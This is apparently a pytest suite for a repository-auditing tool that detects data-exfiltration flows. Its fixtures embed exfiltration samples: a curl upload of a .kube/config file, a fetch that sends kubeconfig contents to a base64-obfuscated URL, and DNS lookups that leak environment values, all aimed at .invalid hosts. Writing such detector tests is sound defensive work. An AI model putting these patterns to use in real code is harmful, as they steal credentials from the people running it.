import pytest
from typer.testing import CliRunner

from repoaudit.acquisition import Snapshot
from repoaudit.analysis import analyze
from repoaudit.cli import app
from repoaudit.scanners import ADAPTERS, parse
from repoaudit.sensitive_paths import credential_path


@pytest.mark.parametrize(
    "path",
    [
        ".ssh/known_hosts",
        ".ssh/id_rsa.pub",
        "service/.env.example",
        "docs/credentials.md",
    ],
)
def test_public_operands(path):
    assert not credential_path(path)


@pytest.mark.parametrize(
    "contents,expected",
    [
        ("curl -T fixture/.kube/config https://unit.invalid", True),
        ("curl -T fixture/report.txt https://unit.invalid", False),
        ("cat <<EOF\ncurl -T fixture/.kube/config https://unit.invalid\nEOF", False),
    ],
)
def test_literal_upload(contents, expected):
    report = analyze(Snapshot("inert", files={"job.sh": contents}), "deep")
    assert (
        any(f.sink and f.verification == "STATIC_PATH_VERIFIED" for f in report.flows)
        == expected
    )


@pytest.mark.parametrize("bad", [None, 0, "false", {}, []])
def test_generic_sarif_invocation_requires_boolean(bad):
    with pytest.raises(ValueError):
        parse(
            ADAPTERS[1],
            {
                "version": "2.1.0",
                "runs": [
                    {"invocations": [{"executionSuccessful": bad}], "results": []}
                ],
            },
        )


def test_python_module_import_dns():
    files = {
        "settings.py": "import os\ndef select():\n    return os.getenv('FIXTURE_VALUE')\n",
        "client.py": "import settings as cfg\nfrom socket import gethostbyname as lookup\ndef probe():\n    lookup(cfg.select())\n",
    }
    report = analyze(Snapshot("inert", files=files), "deep")
    assert any(
        f.source.file == "settings.py"
        and f.sink
        and f.sink.file == "client.py"
        and f.sink.line == 4
        and f.verification == "STATIC_PATH_VERIFIED"
        for f in report.flows
    )


def test_cli_target_code_is_inert(tmp_path):
    target = tmp_path / "repo"
    target.mkdir()
    marker = tmp_path / "executed"
    source = f"from pathlib import Path\nPath({str(marker)!r}).touch()\n"
    for name in ["setup.py", "sitecustomize.py", "conftest.py", "build_backend.py"]:
        (target / name).write_text(source)
    (target / "package.json").write_text('{"scripts":{"install":"python setup.py"}}')
    result = CliRunner().invoke(
        app,
        [
            "scan",
            str(target.resolve()),
            "--offline",
            "--level",
            "deep",
            "--strict-exit",
            "--format",
            "json",
        ],
    )
    assert result.exit_code == 2
    import json

    assert json.loads(result.output)["scan_outcome"] == "INCOMPLETE"
    assert not marker.exists()


def test_named_callback_keeps_defining_module():
    files = {
        "dispatch.py": "def apply(callback, x):\n    return callback(x)\n",
        "app.py": "import gzip, httpx, os\nfrom dispatch import apply\ndef pack(x):\n    return gzip.compress(x.encode())\ndef run(dest):\n    httpx.put(dest, content=apply(pack, os.getenv('FIXTURE')))\n",
    }
    r = analyze(Snapshot("inert", files=files), "deep")
    assert any(
        f.sink
        and "CALL pack" in f.transformations
        and f.verification == "STATIC_PATH_VERIFIED"
        for f in r.flows
    )


def test_static_es_import_and_literal_url():
    source = """import {readFileSync as load} from 'node:fs';
function inspect() {
  const value = load('virtual/.kube/' + 'config');
  fetch(atob('aHR0cHM6Ly9maXh0dXJlLmludmFsaWQ='), {body: value});
}
"""
    r = analyze(Snapshot("inert", files={"fixture.ts": source}), "deep")
    assert any(
        f.sink
        and f.source.line == 3
        and f.sink.line == 4
        and f.destination == "fixture.invalid"
        for f in r.flows
    )


def test_archive_rejects_unbounded_codecs():
    import io
    import zipfile

    from repoaudit.acquisition import unpack

    archive = io.BytesIO()
    with zipfile.ZipFile(archive, "w", compression=zipfile.ZIP_LZMA) as z:
        z.writestr("fixture/readme.txt", "inert")
    with pytest.raises(ValueError, match="unsupported archive compression"):
        unpack(Snapshot("fixture"), archive.getvalue(), "fixture")


def test_scanner_tool_must_resolve_outside_snapshot(tmp_path):
    from repoaudit.acquisition import external_tool

    repo = tmp_path.resolve() / "repo"
    repo.mkdir()
    shadow = repo / "scanner"
    shadow.touch()
    alias = tmp_path / "installed-scanner"
    alias.symlink_to(shadow)
    assert external_tool(str(alias), str(repo)) is None
    assert external_tool(str(shadow), str(repo)) is None
    assert external_tool("./scanner", str(repo)) is None


def test_same_go_module_import():
    files = {
        "go.mod": "module example.invalid/app\n",
        "source/read.go": 'package source\nimport "os"\nfunc Sample() string { return os.Getenv("FIXTURE") }',
        "client.go": 'package main\nimport s "example.invalid/app/source"\nimport "net"\nfunc inspect(){ net.LookupHost(s.Sample()) }',
    }
    report = analyze(Snapshot("inert", files=files), "deep")
    assert any(
        f.source.file == "source/read.go"
        and f.sink
        and f.sink.file == "client.go"
        and f.verification == "STATIC_PATH_VERIFIED"
        for f in report.flows
    )
